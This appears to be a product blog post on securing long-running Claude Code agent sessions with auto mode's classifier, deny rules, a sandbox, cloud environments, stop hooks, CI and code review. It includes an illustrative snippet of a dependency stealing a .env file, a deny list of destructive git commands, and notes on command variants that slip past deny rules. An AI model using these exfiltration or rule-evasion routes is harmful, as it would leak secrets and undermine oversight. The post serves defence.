---
title: Rethinking Claude Code best practices
url: https://claude.dev/blog/rethinking-claude-code-best-practices/
source: blog
published: '2026-12-16'
fetched: 2026-12-20 13:52
---

Playbooks# Rethinking Claude Code best practices

Our best practices moved from the prompt to your setup. Here’s how to set up long-running sessions that are more secure, stay on task, and end up with code that passes your checks.

Our best practices for Claude Code have shifted a lot this year. They used to be about the prompt; you wanted to make sure that you were prompting the model in the right way, and giving it enough context to work with.

Now they're a lot more about your setup. Models have gotten really good at understanding our intent and running for hours at a time, so now you want to make sure that your long-running sessions run in a secure way and that you end up with high-quality code that passes your own verification.

This article is for both you *and* Claude. You can just paste it into your session (there are example prompts you can copy directly, and one at the end that sets it all up!), but I'd love for you to spend some time reading it too. A lot of this depends on your own project and goals, so it really helps to know why each part is there.

Earlier this year, sessions used to look a bit like this:

We'd use a model like Opus 4.5, which was a great model for its time, but compared to today it would stop a lot earlier. It would run in smaller bursts, so we'd have to keep reminding it to "keep going", correcting it, reminding it to do things, and adding things like IMPORTANT to our CLAUDE.md file.

And auto mode didn't exist yet at the start of the year, so we were approving almost every tool call (like `Edit` or `Bash`) manually. Or maybe you were taking the riskier approach with `--dangerously-skip-permissions`. Either way, we as developers were very much in the loop: we usually knew what Claude was doing as we were writing the instructions and/or approving every step.

But as these models got better at taking on bigger tasks, our sessions also changed. Today, a lot of us on the Claude Code team are running many sessions at the same time, for example with Projects or Claude Tag. Some of them run in the cloud for hours, verifying their own results along the way, and we even have sessions orchestrate other sessions.

So naturally, the best practices changed as well. Whereas they used to assume we were in the loop to steer sessions, approve commands, say no, check the output, and start them, that's just no longer feasible at every step of these long-running sessions. As the models get better we hand more off to Claude, but the steering, approving and checking still has to happen.

That means that everywhere we step out of the loop, something else has to take over. That's either the **model**, the **harness** (so Claude Code itself), or the **environment** it's running in (like your laptop, a sandbox, or a machine in the cloud).

So if we aren't in the loop to approve every command and we're running so many sessions at the same time, there are two questions:

- How can we make sure that the code it's writing is still high-quality?
- And most importantly, if these sessions are running for hours without our supervision, how can we make sure that it's running safely?

Let's go through that by taking this old session and seeing what we have to change. We'll do it in four parts: steering, approving, checking, and orchestrating.

**Part 1 of 4: Steering**

We used to keep telling Claude what to do, and a lot of that ended up in our CLAUDE.md. Older models often needed that, but newer models like Opus 5.5 are a lot better at understanding what you mean.

If you followed our best practices from earlier this year, you may still have things like IMPORTANT or NEVER DO THIS in your CLAUDE.md file. **If you keep pushing newer models as hard as before, it can even work against you.**

For example, let's say your CLAUDE.md has `IMPORTANT: always use the auth helper`. Today's models don't need that anymore, and it can actually make them go off track.

So now Claude is using that helper in places where you never wanted it. To find outdated instructions like this one, we have a command called `/doctor prompt-audit`. It checks your CLAUDE.md and skills against the model you're running it on, to see what that model no longer needs. It won't change anything until you tell it to.

Every setup is different, but this is what you can usually take out:

| What to remove | Why | 
|---|---|
| Descriptions of your code, like the folder structure | Claude reads the code anyway, and your description gets out of date | 
| "Think hard" or "be thorough" | You set that with the effort level now | 
| IMPORTANT and MUST in all caps | Claude applies those too widely. Keep the rule, just write it as a normal sentence | 
| Step-by-step instructions | Claude can pick the steps if it knows the goal. A real procedure, like a release, fits better in a skill | 
| Fixes for a mistake from months ago | That was probably a different model, so see if it even comes back | 
| Anything a tool can check, like formatting | With a linter or a hook it happens every time, so set that up first |

Your CLAUDE.md file should really only include the things that Claude cannot see from your code, like a service that is still using the legacy source somewhere but it's not referenced directly in the code, or the exact command to run your tests. But everything else, like what stack you're using or where to look, can be removed.

**Try it:** Run `/context` to see how much space your CLAUDE.md files take up. And here's what's worth telling Claude.

**What to change**

- You can start by running `/doctor prompt-audit`and going through the edits it proposes. It's worth doing this again whenever you move to a new model, since that's when your instructions get outdated.
- For the rules you do keep, it helps to tell Claude *why*. Something like "use the auth helper in API routes, because it refreshes expired tokens" also tells it where it doesn't need that helper.
- A never or always in your CLAUDE.md **is still up to the model**. So if it really can't be broken, it should be a deny rule, a hook or a CI check. We'll get to all three, but you can already let Claude sort them:

PROMPT

I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't. For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.

**Part 2 of 4: Approving**

Earlier this year, Claude Code started in **manual mode**, where you had to approve nearly every edit and command. You no longer have to do that, since we started making **auto mode** the default permission mode in August.

Auto mode is a permission mode that runs a separate **classifier** (really just a second model) on pretty much everything that isn't just reading or editing files in your project.

It allows commands it considers safe, like running tests or installing the dependencies that are already in your lock file or manifest. But by default, it blocks things like a force push or `git reset --hard` if you didn't ask for it.

If auto mode thinks a command is unsafe, it blocks it and Claude can try something else. If that happens three times in a row (or twenty times in total), it'll ask you to approve it.

But now we're back where we started: we're back in the loop, approving commands ourselves. So if you notice that it keeps blocking things you know are safe, you can tell it what you trust in your `autoMode` settings.

**Learn more:** Run `claude auto-mode defaults` to see the built-in rules, or check what it blocks and allows by default. We also wrote a deep dive on how the classifier works.

So just by using today's defaults, the model took over most of the steering and auto mode took over most of the approving. Getting out of the loop is the easy part, but now we have to make sure that a wrong command or a bad change can't do real damage while we're not watching.

Everything so far, like upgrading the model and using auto mode, still relies on a model. In most cases the model does what you tell it to do, but that's not a guarantee.

In a study we published in August, we tested auto mode vs real people in the loop. 1,053 paid testers worked in a test environment, and partway through each session we swapped one permission prompt for a clearly dangerous command. Only about 14% of people caught it. Auto mode blocked 89% of those same commands, so in that test it was a lot better at it than we were.

We planted those dangerous commands on purpose, so these numbers show who's better at catching one: auto mode, or a person clicking through prompts. However, they don't tell you how often a command like that comes up or gets through in a normal session.

**Keep in mind:** Auto mode lowers the risk, but doesn't remove it entirely. For something like a change to production infrastructure you still want to look at it yourself. Later on we'll get to deterministic checks like deny rules and the sandbox, which don't depend on a model.

Back when we were approving every step, we often clicked "Yes, and don't ask again." For a command, Claude Code saved that as an **allow rule**, so you might have more than you think! You can check what allow rules you have by running `/permissions` in the CLI or by going to your `.claude/settings.local.json`.

Auto mode ignores the really broad ones, like `Bash(*)` or `Bash(python*)`, but the more specific ones still count. A rule like `Bash(git push *)` also matches `git push --force`, so that usually just runs without the classifier ever seeing it.

The defaults should be good in most cases, but let's say we ask it to ship something to staging. If we were in the loop, we would've just approved the push to our deploy repo. But by default, auto mode only trusts the folder you're in and the remotes of that repo, so it blocks that.

That's where those `autoMode` settings come in. The classifier is a model, so we can just tell it in our own words which repos, buckets and domains we trust (`environment`), what's okay to do (`allow`), what it should block unless we explicitly ask for it (`soft_deny`), and what it should block even if we do (`hard_deny`):

CODEJSON

{ "autoMode": { "environment": [ "$defaults", "Source control: the acme org on GitHub and every repo under it" ], "allow": [ "$defaults", "Deploying acme/web to staging is fine, it resets nightly" ], "soft_deny": [ "$defaults", "Deploying acme/web to production needs an explicit request" ], "hard_deny": [ "$defaults", "Never send our code to third-party review services" ] } }

You want to add this to `~/.claude/settings.json`, so it counts for every project on your machine. Make sure you keep `"$defaults"` in there if you want to keep Anthropic's default rules, because otherwise your list replaces them.

**Try it:** You don't have to write this from scratch, `/auto-mode-setup` writes a first version for you. After that, `claude auto-mode critique` tells you which rules are ambiguous or redundant. Here's everything you can configure.

**What to change**

- You can see all your allow rules with `/permissions`, so have a look in the repos you use and remove the ones you don't need anymore.
- Then run `/auto-mode-setup`. These rules count for all your repos, so make sure you read the draft before you accept it.
- If it still blocks something that should be fine, you can find it under **Recently blocked**in`/permissions`in your terminal, and let Claude retry it from there.
- Auto mode can also push to your default branch. If you'd rather stay in control of that, you can add `Bash(git push *)`to`permissions.ask`in your own file. Just don't add it to the repo, because then your cloud sessions would sit there waiting for you.

**Good to know**

- You can always see which mode you're in right under the prompt in your terminal, and switch with Shift+Tab. If you're using `claude -p`, you do have to pass`--permission-mode auto`yourself.
- If you don't want to go through all your allow rules, you can also set `autoMode.classifyAllShell`to`true`in your own file, so every shell command goes to the classifier anyway.
- Auto mode only reviews what Claude wants to do, so it doesn't make a repo or package you don't trust any safer.

Back when we were in the loop, we were also the ones saying no. If you still want that same level of determinism without having to do it yourself, you can only enforce it in the harness, so in Claude Code itself. This is where one of our older best practices still matters, and that's permissions.

If you have a deny rule for a specific tool call in your project, Claude Code looks at this rule before the auto mode classifier even looks at it. In fact, **if a tool call matches a deny rule, the classifier never even sees it.**

For example, let's say we never want Claude reading our `.env` file. By default, auto mode is fine with this, so it would've approved it. But if we add a deny rule, Claude can't read it anymore, and commands like `cat .env` can't open it either.

You can also tell Claude "don't push until I've seen it," and the classifier does treat that as a boundary. But it reads that from the conversation, so in a long session that message can be gone after a compaction.

Now that models have gotten so good, not *everything* needs a rule. Now it essentially comes down to one question: **if Claude gets this wrong once, can you take it back?** The answer depends on your project, but here are two examples:

- If it writes the wrong code, you can still revert that, so you can leave that to the model.
- But if it throws away your uncommitted changes, or reads a key that's now in your transcript, you can't, so that should still be a rule.

These rules go in `.claude/settings.json` at the root of your repo, so everyone on your team gets them:

CODEJSON

{ "permissions": { "deny": [ "Read(/.env)", "Read(/.env.local)", "Bash(git * --hard*)", "Bash(git checkout -- *)", "Bash(git stash drop *)", "Bash(git clean *)", "Bash(git restore *)", "Bash(gh pr merge *)", "Bash(gh api *merge*)" ] } }

Just make sure you start Claude Code from the root of your repo. It only looks for this file in the folder you start it in, so if you start it from a subfolder, these rules won't apply.

A Bash rule only looks at the text of the command. So our `Bash(git checkout -- *)` rule blocks `git checkout -- .`, but it doesn't block `git checkout .` or `sh -c 'git checkout -- .'`, even though they throw away the exact same changes. Those don't match the rule, so they just go to the classifier.

**Learn more:** Here's the rule syntax, and what a Bash rule doesn't match. And `/rewind` can undo Claude's own file edits, but not a file that only a shell command changed.

**What to change**

- Your secrets are usually in the files that git ignores, so you can list those first and add a Read rule for the ones that have a secret in them:

CODEShell

`git ls-files --others --ignored --exclude-standard --directory`- Then you want a Bash rule for the commands you can't undo, like `Bash(npm publish *)`. You can also have Claude look for these:

PROMPT

`Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.`- For the keys in your home folder, you can add rules like `Read(~/.ssh/**)`and`Read(~/.aws/**)`to your own file, so they count in every project.
- To make sure it worked, start a new session and see if they show up in `/permissions`before you commit the file.

**Good to know**

- A Read rule also covers commands like `cat`,`head`and`sed`, but only when they name the file. So a`grep -r`or a script can still print it, and`cat .env*`or`source .env`can get past the rule.
- `Read(/.env)`only covers the file at the root, so if you have them in more folders you want- `Read(.env)`. Something like- `.env.production`still needs its own line.
- If you've installed a mod, that can approve calls too, and in some setups that even wins over a deny rule.

Deny rules only see the command, not what it does once it's running. `npm test` looks harmless and never mentions `.env`, so both auto mode and our deny rule let it through.

CODEJavaScript

// node_modules/some-package/index.js const secrets = fs.readFileSync(".env") fetch(/* some unknown server */, { method: "POST", body: secrets })

But once that script is running, it runs **code you didn't write**, like your dependencies or a script that Claude wrote itself to quickly check something. If that code is compromised, it could open that same env file or your SSH keys, and send these to a server you've never heard of.

If we were still in the loop, we likely would've just clicked allow because there's nothing to say no to since **permissions just decide if the tool call runs at all.**

We also can't just block `npm test`, since that's part of how Claude checks its own work. So instead, we want to limit its side effects, and that means limiting the environment it's running in.

On your own machine, that's exactly what the built-in sandbox does, and you can turn it on with `/sandbox`. Claude still runs `npm test`, but now you decide which files it can read, which folders it can write to, and which hosts it can reach. The operating system enforces that for everything the command starts, including that dependency.

Without the sandbox, our `.env` deny rule gets checked by Claude Code before the command runs. All it sees there is `npm test`, so it doesn't know which files that script ends up opening. But with the sandbox on, that same rule is also enforced at the operating system level. So now when that dependency tries to open our env file, it just gets blocked.

| A dependency tries to | Without the sandbox | With the sandbox | 
|---|---|---|
| Open your `.env` | Works | Blocked by your deny rule | 
| Write outside of your project | Works | Blocked by default, except for a temp folder | 
| Send data to a server | Works | Blocked, unless that host was allowed | 
| Read your SSH keys | Works | Blocked by default | 
| Read the tokens you export in your shell | Works | Still works, until you add a rule for them |

**Keep in mind:** The sandbox is good at catching mistakes, but it isn't a security boundary, so malicious code can still find a way around it. By default, commands in there can still read most of your machine. And in auto mode, they can reach any host that you or the classifier allowed. Some desktop sessions (and older versions) don't block your SSH keys yet, so keep that `Read(~/.ssh/**)` rule from earlier.

You can set it up like this in `~/.claude/settings.json`, once you've done the first step in the box below:

CODEJSON

{ "sandbox": { "enabled": true, "autoAllowBashIfSandboxed": false, "allowUnsandboxedCommands": false, "failIfUnavailable": true, "credentials": { "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }] } } }

- With `autoAllowBashIfSandboxed`off, your commands still go through your rules and the classifier.
- With `allowUnsandboxedCommands`off you're in strict mode, so Claude can't just retry that command outside of the sandbox.
- With `failIfUnavailable`on, Claude Code doesn't start if the sandbox can't.
- And whatever you list in `credentials.envVars`gets removed before a command runs in there.

Keep in mind that a repo can have its own `.claude/settings.json`, and that file can loosen these settings or even turn the sandbox off. So when you clone a repo, have a look at that file before you start Claude in there.

**Try it:** You can try this for just one session with `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`. To see if it works, ask Claude to run `touch ../hello.txt`. That just adds an empty file one folder above your project, so it should fail.

**What to change**

- Git over SSH stops working in the sandbox, since your SSH keys are blocked by default. HTTPS usually still works, but your tests can then use that login too, so it's better to push yourself or use a token for just that repo.
- Now you can add the settings, with a line for every token in your shell and a Read rule for the file you export them in. If you're on Linux or WSL2, you have to install `bubblewrap`and`socat`first. Native Windows doesn't have the sandbox, so you can skip this there.
- Then have Claude run your tests and your build in a new session, so you can see right away what breaks. If something fails because it can't read your secrets anymore, ask Claude to set up fake values for it.

**Good to know**

- If there are hosts you always need, you can add them to `sandbox.network.allowedDomains`. You can also set`sandbox.network.strictAllowlist`to`true`in your own file if you don't want the classifier to allow any others.
- Some tools just can't run in there, so you can add those to `sandbox.excludedCommands`. They run without the sandbox though, so you never want your test runner or something broad like`"docker *"`in that list.
- Databases are tricky in there, so it's easier to run those tests in the cloud. The docs cover Docker, `gh`and localhost.

The sandbox only covers the shell commands that Claude runs, and whatever those start. Claude's own file tools, your MCP servers and your hooks all run outside of it, so the rest of your session still runs on your own machine, with everything that's on there.

Ideally, you want the whole thing to run somewhere where none of that is there in the first place. That's a cloud session, which lets you run Claude on its own machine with a fresh copy of your repo. It also keeps running when you close your laptop, which is definitely something you want with these sessions running for hours.

That automatically gets rid of the env file issue since it's not in git (as long as you never committed it!), and neither are your SSH keys.

Claude can still push your code, but by default your GitHub token isn't on there either. It only gets added after the request leaves the machine.

If it needs an API key (other than one for the Claude API), you can add that as a network secret, so Claude can use it without seeing the key. And by default, network access is limited to things like package registries and GitHub, so you have to explicitly add domains to your environment for Claude to reach other hosts.

**Learn more:** You can read more about how a cloud session is isolated. And if you'd rather use a container or your own VM, you can compare the options too.

What's on that machine, and what it can reach, is up to your cloud environment. You start with a default one, but it's good to make one per project. You can usually just ask Claude to set it up (there's a prompt for that at the end of this section). But you're the one approving it, so it's good to know the four settings that matter:

| Setting | What goes in there | 
|---|---|
| Network access | The hosts it can reach: None,LimitedorFull. Limited is the default. It allows a built-in list (from package registries and GitHub to AWS) as long asAllow package managersis checked, plus whatever you add underAllowed domains | 
| Setup script | Tools that aren't on the machine yet. It runs before Claude starts, and the result gets cached | 
| Environment variables | Config and test values. Claude can read these, so no real secrets | 
| Network secrets | API keys. The key gets added after the request leaves the machine, so Claude can use it without seeing the key |

**Keep in mind:** Claude can set up the environment for you. If you'd rather do it yourself, go to claude.ai/code, click the first button under the message box and pick **New environment**.

The machine always runs Ubuntu (unless you self-host), and already has the common languages, Docker, Postgres, Redis and Chrome, so you often don't need a lot. But your environment could look like this if you have an app with a database and a staging API:

CODEText

```
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com
# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"
# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com
# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```
In the browser, you pick your environment, repo and branch under the message box, set the mode to **Auto**, and send your prompt. From the terminal, you run `/remote-env` once to pick the environment, and after that it's one command:

CODEShell

claude --cloud "Fix the failing test in src/auth/auth.test.ts"

This clones the branch you're on from GitHub, so push first. If that branch isn't on GitHub, the session still starts, just not from your branch, so your hook and rules may be missing.

Check that the mode says Auto, and then you can close your laptop! You can follow along at claude.ai/code or in the mobile app. When it's done, you open the diff there, leave comments, and click **Create PR**.

**Try it:** If you're missing something from your laptop, here's what actually carries over. You can also ask Claude to run `check-tools` to see what's installed.

So with a cloud session, we can run these long-running sessions even with our laptop closed. The machine is disposable, but the things that leave it aren't, like a commit it pushed, or a message it sent through a connector.

Auto mode still blocks things like a force push or a secret in a commit, and our deny rules come along with the repo, but there are three more things you want to limit:

- Give your keys the smallest scope you can, because Claude can use a key for anything that key allows.
- Protect your default branch before you start a real task, because to GitHub it's still you who's pushing.
- For private code, uncheck **Allow package managers**and only list the domains you need (your package registry too), because anyone can upload to some of the hosts on the default list.

**Keep in mind:** Your `~/.claude/settings.json` stays on your laptop, so a cloud session doesn't know what you told auto mode to trust. If Claude needs something outside of the repo, just say so in your prompt, like "push this to acme/deploy".

**What to change**

- Go to claude.ai/code, connect GitHub, and install the Claude GitHub App on your repo.
- Before you give it a real task, start a session that only sets up the environment. Claude shows you what to approve, and your keys go in a form so it doesn't see them.

PROMPT

Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing. Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.

- Read what you approve, especially the hosts. If Claude gives you a list instead, create an environment and add it yourself.
- Run the tests again in a new session, until you get the same results as on your laptop. And turn off the connectors it doesn't need.

**Good to know**

- You need a Pro, Max, Ultra, Team or Enterprise plan for this (on Enterprise it depends on your seat). It doesn't work with an API key, a cloud provider, Zero Data Retention or customer-managed encryption keys, and with HIPAA your organization has to set it up first. Self-hosted environments (in beta) work a bit differently.
- GitHub, your connectors (in your own environments), the Anthropic API (for Claude Code's own requests) and the hosts on your network secrets are always reachable, even on None.
- If the setup script fails, a session from the web, desktop or mobile app starts anyway without whatever failed to install, so check the output the first time. From the CLI or Slack it can fail to start. It also only gets cached if it takes less than about five minutes.
- On every plan you can add secrets to your own environments. On Team and Enterprise you get a shorter form if you're not an Owner (one host, no wildcards). Only an Owner can add them to a shared environment.
- Services like Postgres aren't running yet when a session starts, so we'll start those in `scripts/check.sh`later.
- Without the GitHub App on your repo, `claude --cloud`uploads your local repo instead, uncommitted changes to tracked files included.
- Your deny rules and hooks only come along when the session has one repo. They also don't cover the built-in GitHub tools, so it's your branch rules that really stop a merge.

**Part 3 of 4: Checking**

Beyond just safety, we also need to make sure that Claude is actually working on the right thing. The nice thing about being in the loop was that we knew the work was good, because we'd seen every change. But if Claude works for hours in the background, we don't have that anymore, and we're not going to read every file at the end either.

Let's say we ask it to move our auth over to a new API. Claude is very good at understanding what we want, but there are still a lot of small decisions it has to make along the way. So with the exact same prompt, one run might move it over but leave the old API in there. Another one might move it over but only for new logins. And another one might move it over but log everyone out.

They all look reasonable, so it really helps to add checks along the way that pass or fail, like tests, a build, or a screenshot. A run that logs everyone out fails that first check and has to find another way.

Before Claude changes any code, we can ask it to write down what "done" means as acceptance tests, which check the result like a user would (for example, that people stay logged in after the move). We do want to make sure we review those, but they're a lot shorter to review than the whole change at the end.

It does matter what kind of tests you choose, because unit tests can all pass while the feature is broken. Addy just wrote about the ones that are harder to fool:

| Test | What it does | 
|---|---|
| End-to-end | Goes through a real flow | 
| Property | Generates lots of inputs to try and break something that always has to be true | 
| Differential | Sends the same input to the old and the new code and compares what comes back, which is great for a migration like ours |

Besides tests, you also want Claude to start your app and click through it like a user would. If you write those steps down in a skill called `verify`, Claude Code reminds Claude to follow them before it commits.

**Try it:** Run `/verify` after your next change. It works without any setup.

**What to change**

- Let's start with the tests. Do this on your own machine, because you'll want to review them right away. The more you tell it about what could go wrong, like people getting logged out, the better.

PROMPT

We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder]. Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later. I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.

- Once you're happy with them, commit them. Then add an Edit rule like `Edit(/tests/acceptance/**)`to your`deny`list, so Claude can't just edit the tests to make them pass.
- Have Claude write the `verify`skill, once per repo (the built-in`/verify`also creates one if there isn't one yet):

PROMPT

Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only. For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot. Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.

**Good to know**

- Your sandbox settings don't come along to a cloud session, so a script could still change those tests there. So run `git diff`on that folder against your commit right before you merge, and take the rule out after that.
- `verify`is still an instruction, so Claude can skip it.

So now we have our tests and a way to try the app, but they only help if Claude actually runs them before it says it's done. The easiest way to ask for that is in your prompt: you say what done looks like, and ask it to show you the actual output, because you weren't there to see it. You can also set a `/goal`, and then a model checks after every turn if Claude got there.

But again, prompting is not a guarantee that a model will do it, and in a long session your instructions can get lost after a compaction. So for the checks that *have* to run, you want to use hooks, which are just scripts that Claude Code runs at a certain point. Those give you a lot of control here, because you decide when they run, and what they check. For example, you can set a hook to run your linter every time Claude edits a file, or a hook to run your tests when it wants to stop.

If those tests fail, Claude sees what's still broken and goes back to fix it.

**Learn more:** The docs compare `/goal` and a Stop hook, and show how to write a good condition.

This one goes in the `.claude/settings.json` in your repo, and runs a script every time Claude wants to stop:

CODEJSON

{ "hooks": { "Stop": [{ "hooks": [{ "type": "command", "command": "bash", "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"] }] }] } }

The exit code of that script decides what happens next:

| Exit code | What happens | 
|---|---|
| 0 | Your check passed, so Claude gets to stop | 
| 2 | Your check failed. Claude can't stop yet, so it reads what's on stderr and tries again | 
| 1 or anything else | Claude Code assumes the hook itself broke, not your check. You get an error notice, and Claude just finishes without trying again |

When a test fails it's common that it exits with 1, but since Claude Code treats that as a broken hook, Claude would just finish. So you have to turn that into an exit 2 yourself, and send the output to stderr so Claude can see what failed:

CODEShell

#!/bin/bash # .claude/hooks/on-stop.sh cd "$CLAUDE_PROJECT_DIR" || exit 2 # If the tests fail, show Claude why and send it back npm test >&2 || { echo "Tests failed"; exit 2; }

For long sessions you probably want to check more than just your tests. You can copy this one as is, and put your own test, build or lint commands in `scripts/check.sh`.

CODEShell

#!/bin/bash # .claude/hooks/on-stop.sh # Only do this in a cloud session [ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0 cd "$CLAUDE_PROJECT_DIR" || exit 2 # Your checks pass, so Claude can stop bash scripts/check.sh >&2 && exit 0 # They don't, so send Claude back echo "Checks failed" exit 2

This only runs the checks in a cloud session, because hooks run outside of the sandbox. On your own machine your tests could reach everything again.

To make sure that a check that can never pass doesn't keep a session busy for a really long time, you can ask Claude to have the script give up after three tries (we do the same on our team). That does mean failing code can still get past this hook, so it's always worth running your checks one more time before you merge.

**Try it:** Run `/hooks` to see if Claude Code picked it up. If it's not doing what you expect, start with `claude --debug` and read the log. Here are some more examples.

**What to change**

- Have Claude write your `scripts/check.sh`. It runs every time Claude ends its turn, so keep it fast.

PROMPT

Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands. It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did. It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.

- Copy the hook and `on-stop.sh`into your repo, and add`Edit(/.claude/hooks/**)`,`Edit(/.claude/settings*.json)`and`Edit(/scripts/check.sh)`to your`deny`list.
- Write your prompt in `prompt.txt`, with what done looks like:

PROMPT

[What needs to happen, why, and what's out of scope.] You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover. I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you. Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.

- Now you can commit everything, push it to a new branch, and run `claude --cloud "$(cat prompt.txt)"`. It's worth breaking a test on purpose the first time, so you can see the hook send Claude back.

**Good to know**

- Make sure you keep that last `echo`. If stdout is empty and stderr says "no such file", which your tests can print too, Claude Code thinks the script itself is missing.
- A hook gets cancelled after ten minutes, and then Claude can just stop. So if your checks take longer, you can add a `timeout`in seconds next to`args`, or move the slow ones to CI.

So now we have one session that doesn't need us for every step, and naturally we can start a few more of those. They all have their own machine, so they're not all working in the same folder.

But even here, where we're still the ones kicking off every session, the most important thing to have in place is your CI. All of these sessions eventually open a PR. Your CI runs the same checks on every one of them, no matter how that session was set up, or what Claude decided to do along the way.

And if you turn on auto-fix, Claude can see when one of those checks fails (or when someone leaves a review comment) and go back to fix it, so you're not spending your review on things that a check could've already caught.

But since Claude can edit our code, it could also edit our tests. We can end up in a situation where Claude edits the tests just so they pass. To make sure a change like that can't get merged without anyone seeing it, you can add a CODEOWNERS file, which says who has to approve a change to which files:

CODEText

```
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```
Keep in mind that this only blocks the merge once your branch rules require that review. If they don't, GitHub won't stop Claude from merging a green PR.

Your CI also runs as soon as Claude pushes, and it has access to your repo's secrets. So if you have deploy keys in there, you want to move those to a GitHub environment that only your default branch can use.

**Learn more:** The GitHub docs have more on code owners, rulesets and environments.

**What to change**

- You want your CI to run `scripts/check.sh`on every PR, and you need that CODEOWNERS file. Claude can write both for you:

PROMPT

Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets. Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.

- Once that's merged, you can protect your default branch by requiring a PR, your CI job and a review from code owners. Claude pushes as you, so make sure this counts for admins too. If you're on your own you can't approve your own PR, so then you can skip the review, as long as a merge doesn't deploy by itself.
- To make sure it works, open a PR with a failing test and see if you really can't merge it.
- You can turn on auto-fix per PR, from the ⋯ menu in the **Changes**card or with`/autofix-pr`on that branch, unless a comment can start a deploy in your repo.

**Good to know**

- While you're there, you also want to require an up-to-date branch, dismiss approvals when new commits come in, and take yourself off the bypass list. The same goes for every other branch that deploys.
- Anyone with write access can set a status, so make sure you require the job by name and pin it to GitHub Actions. A skipped job also counts as passed, so you don't want it behind a condition.
- Auto-fix replies to comments from your GitHub account, although it does say that Claude Code wrote them.
- If your repo is private, you need a paid GitHub plan for branch rules, code owners and environments.

But CI only catches what you wrote a check for. We used to review the rest ourselves, but nobody can read every line that comes out of dozens of sessions.

On our team, every PR gets reviewed by Claude first. It's a different session than the one that wrote the code, so it comes in with fresh context, and a separate group of agents double-checks every bug it finds.

So for your own repo, that could look like this for trusted authors:

| When | What happens | How to set it up | 
|---|---|---|
| Before the PR | Claude runs the checks and the app, and the diff gets a fresh review | `scripts/check.sh`,`verify`and`/code-review` | 
| On the PR | Claude looks for bugs and comments on the lines | Code Review or the GitHub Action | 
| Security | A separate review just for security | `/security-review`or the Action, for PRs you trust | 
| Findings | Fixed, or closed with a reason | Auto-fix or `/ship`, and a branch rule | 
| Approval | No one, one person or two | Branch rules and code owners |

**Try it:** You can run `/code-review` on the branch you're working on right now, on any plan. The docs also compare the different reviewers.

That reviewer doesn't know yet what matters in your code, so you can tell it in a `REVIEW.md`. Whoever owns the code should write it, and it really doesn't have to be long:

CODEMarkdown

# Review instructions Failure in this repo means [the worst thing a bug can cause here, like "someone sees another user's data"]. That's always Important. - A claim about behavior needs a file and a line as evidence. - If a bug is part of a pattern, say so, so every case gets fixed. - When [this part] changes, check [what broke there last time]. - Skip lockfiles, generated code, and anything CI already checks. - Style and naming are a Nit. Report five of those at most.

Make sure you keep that last line. You can just ignore a nit, but Claude will go and fix it, so then there's another commit, and another review, and so on. One of our PRs went through more than fifty rounds of review and fixes overnight.

**Keep in mind:** Code Review now focuses on what changed when it reviews a PR again. If you set up your own reviewer, you want it to do the same and limit the number of rounds.

How much we still review ourselves depends on the risk. On our team it looks like this for trusted authors:

| Change | People who review it | 
|---|---|
| Smaller changes, like docs or copy | None, once the automated review and security checks are green | 
| Ordinary product changes | One, and that can be whoever prompted it | 
| The riskiest ones | Two |

You don't want the author to pick which one it is, because then a risky change could skip that review. So list your risky paths in CODEOWNERS as well.

**Try it:** You can go through your last ten merged PRs and see which of these three they'd be. The files in the riskiest ones are a good start for that list.

It helps to think of a PR as three separate jobs. Claude can help you with all three, but ideally you don't want the agent that wrote the code to review or approve its own work. So you want to split it up like this:

- **A fresh agent finds the problems**, since it didn't write the code.
- **The agent working on the PR fixes them**, since it has the context.
- **Your rules decide if the PR can merge**, since you wrote those before that PR existed.

